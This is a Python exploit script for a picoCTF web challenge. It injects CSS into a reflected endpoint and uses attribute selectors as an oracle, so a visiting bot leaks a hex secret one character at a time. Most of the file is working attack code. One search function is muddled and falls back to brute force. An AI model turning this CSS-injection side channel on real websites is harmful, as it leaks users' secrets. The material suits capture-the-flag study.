#!/usr/bin/env python3
"""
paper-2 - CSS-based oracle exploit for picoCTF

Challenge: Hard Web (500 pts)
Target: https://lonely-island.picoctf.net:50307/

Vulnerability:
  The /secret endpoint reflects the user's `payload` parameter into the HTML
  response, which also contains the bot's secret in a `body[secret=...]` attribute.
  CSP: `default-src 'self' 'unsafe-inline'; script-src 'none'`
  
  By injecting CSS into /secret, we can use attribute selectors to conditionally
  make requests to /flag based on the secret's prefix. The /flag endpoint does
  `redis.getdel('secret')` which atomically deletes the secret.
  
  After the bot visit, we can check /flag to see if the secret was consumed
  (indicating the CSS condition matched) or not.

Exploit flow:
  1. Upload an HTML file with meta refresh to /secret?payload=<CSS>
  2. CSS uses `body[secret^="KNOWN_PREFIX+CHAR"] { background: url(/flag?secret=t); }`
  3. Make bot visit the file
  4. Poll /flag to check if secret was consumed
  5. Binary search each hex character position
"""

import requests
import random
import string
import time
import re
import sys
import urllib.parse

BASE = "https://lonely-island.picoctf.net:52102"

# Ignore SSL warnings
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def random_id(length=6):
    return ''.join(random.choices(string.ascii_lowercase, k=length))


def upload_file(content, content_type="text/html"):
    """Upload a file and return its ID."""
    s = requests.Session()
    r = s.post(f"{BASE}/upload", 
               files={"file": ("exploit.html", content, content_type)},
               verify=False, allow_redirects=False)
    loc = r.headers.get("Location", "")
    file_id = loc.split("/")[-1] if "/" in loc else None
    return file_id


def trigger_visit(file_id):
    """Trigger a bot visit to a file. Returns True if visit started."""
    s = requests.Session()
    r = s.get(f"{BASE}/visit/{file_id}", verify=False)
    return "visiting" in r.text


def check_flag_consumed():
    """Check if the /flag endpoint's secret has been consumed.
    
    Returns:
        "wrong" -> secret still exists (condition false or bot hasn't acted)
        "nice try" -> secret was consumed (condition true)
        "flag" | flag text -> we got the flag
    """
    s = requests.Session()
    r = s.get(f"{BASE}/flag?secret=anything", verify=False)
    text = r.text.strip()
    if text == "wrong":
        return "wrong"
    elif text == "nice try":
        return "nice try"
    else:
        return text  # likely the flag


def test_condition(known_prefix, test_char):
    """
    Test if secret[position] == test_char, where position = len(known_prefix).
    Uses CSS `body[secret^="PREFIX+CHAR"]` to conditionally fire a request to /flag.
    
    Returns True if the condition matches (secret starts with known_prefix + test_char).
    """
    uid = random_id()
    full_prefix = known_prefix + test_char
    
    # CSS payload injected into /secret
    css_payload = f"""<style>
body[secret^="{full_prefix}"] {{ background: url(/flag?secret=x); }}
</style>"""
    
    # The main exploit file: refresh to /secret with our CSS payload
    encoded_payload = urllib.parse.quote(css_payload)
    refresh_url = f"/secret?payload={encoded_payload}"
    exploit_html = f"""<html><head>
<meta http-equiv="refresh" content="0;url={refresh_url}">
</head><body>Testing...</body></html>"""
    
    # Upload exploit
    fid = upload_file(exploit_html)
    if not fid:
        print(f"  [!] Upload failed")
        return None
    
    # Trigger visit
    if not trigger_visit(fid):
        print(f"  [!] Visit trigger failed (browser may be busy)")
        return None
    
    # Wait a moment for the bot to navigate and CSS to fire
    time.sleep(2)
    
    # Poll /flag to see if consumed
    result = check_flag_consumed()
    
    if result == "nice try":
        # Secret was consumed -> CSS condition matched
        return True
    elif result == "wrong":
        # Secret still exists -> CSS condition didn't match (or race condition)
        return False
    else:
        # Got the flag
        print(f"\n[!!!] FLAG: {result}")
        return result


def wait_for_bot():
    """Wait until the bot is available (browser_open is False)."""
    s = requests.Session()
    while True:
        r = s.get(f"{BASE}/visit/1", verify=False)
        if "browser still open" not in r.text:
            return
        print("  [*] Bot busy, waiting 10s...")
        time.sleep(10)


def binary_search_char(known_prefix, attempts=1):
    """
    Binary search to find the next character of the secret.
    The secret is hex (0-9, a-f).
    
    Returns the character found, or None.
    """
    hex_chars = "0123456789abcdef"
    low, high = 0, len(hex_chars) - 1
    
    while low < high:
        mid = (low + high) // 2
        # Test characters in [low, mid]
        test_chars = hex_chars[low:mid+1]
        
        # We need to check if the secret starts with prefix + ANY of test_chars
        # CSS can only test one prefix at a time.
        # Instead of batch test, let's test one character at a time
        # (simpler and more reliable)
        
        # Test the MID character first
        result = None
        char_to_test = hex_chars[mid]
        max_attempts = 3
        
        for attempt in range(max_attempts):
            if attempt > 0:
                wait_for_bot()
            result = test_condition(known_prefix, char_to_test)
            if result is True or result is False:
                break
            print(f"    Retry {attempt+1}...")
        
        if result is True:
            # Character at mid matches - search upper half
            # Wait, if mid matches, we found our character
            return char_to_test
        elif result is False:
            # Character at mid doesn't match - search lower half... no wait
            # Actually, we're testing if known_prefix + char matches.
            # If this fails, the correct char might be in a different range.
            # Binary search is trickier with boolean oracle.
            
            # Simpler: just try all chars one by one
            for c in hex_chars:
                result = None
                for attempt in range(max_attempts):
                    if attempt > 0:
                        wait_for_bot()
                    result = test_condition(known_prefix, c)
                    if result is True or result is False:
                        break
                if result is True:
                    return c
                elif result is False:
                    continue
            return None
        
        # For binary search, if mid char matches, go left. If not, go right.
        # But we already checked mid. Let's restructure.
        break  # fallback to linear
    
    return None


def brute_force_next_char(known_prefix):
    """
    Brute force the next character by trying all hex chars.
    """
    hex_chars = "0123456789abcdef"
    
    for c in hex_chars:
        print(f"  Testing: {known_prefix + c}")
        result = None
        max_attempts = 3
        
        for attempt in range(max_attempts):
            if attempt > 0:
                print(f"    Waiting for bot...")
                wait_for_bot()
            result = test_condition(known_prefix, c)
            if result == True or result == False:
                break
            if isinstance(result, str) and "picoCTF" in result:
                print(f"\n[!!!] FLAG: {result}")
                return None  # signal completion
            print(f"    Retry {attempt+1}...")
            time.sleep(2)
        
        if result == True:
            print(f"  [+] Found: {known_prefix + c}")
            return c
    
    return None


def main():
    print("=" * 60)
    print("paper-2 - CSS Oracle Exploit")
    print("Target:", BASE)
    print("=" * 60)
    
    # First, let's verify the oracle works
    print("\n[Step 0] Waiting for bot to be available...")
    wait_for_bot()
    print("\n[Step 0] Testing oracle...")
    
    # The default secret (when no cookie) is "0123456789abcdef".repeat(2)
    # Test if the secret starts with "0" (which it should for the default)
    
    # Upload a test file with CSS that tests for prefix "0"
    known = ""
    result = test_condition(known, "0")
    print(f"  Test 'starts with 0': {result}")
    
    if result is None:
        print("\n[!] Oracle test failed. Checking server state...")
        # Check if server is accessible
        r = requests.get(f"{BASE}/", verify=False)
        print(f"  Server: {r.status_code}")
        r = requests.get(f"{BASE}/secret", verify=False)
        print(f"  Default secret: {r.text[:80]}")
        return
    
    if result == True:
        print("  [+] Oracle works! Condition matched (correct start).")
    else:
        print("  [*] Oracle works but condition didn't match.")
    
    # Now use brute force to find the next character
    print("\n[Step 1] Finding first character...")
    c = brute_force_next_char("")
    if c:
        print(f"\n[+] First char: {c}")
        known = c
    else:
        print("[-] Could not find first character")
        return
    
    # Continue for all 32 characters
    for pos in range(1, 32):  # find all 32 chars
        print(f"\n[Step {pos+1}] Finding character at position {pos}...")
        c = brute_force_next_char(known)
        if c is None:
            print(f"  [-] Failed at position {pos}")
            break
        if isinstance(c, str) and c.startswith("picoCTF"):
            print(f"\n[!!!] FLAG: {c}")
            return
        if c:
            known += c
            print(f"  [*] Known prefix: {known}")
        else:
            print(f"  [-] Failed at position {pos}")
            break
    
    print(f"\n[*] Recovered: {known}")
    
    # If we got all 32 chars, call /flag directly
    if len(known) == 32:
        print("\n[*] Calling /flag with full secret...")
        r = requests.get(f"{BASE}/flag?secret={known}", verify=False)
        print(f"  Response: {r.text.strip()}")


if __name__ == "__main__":
    main()
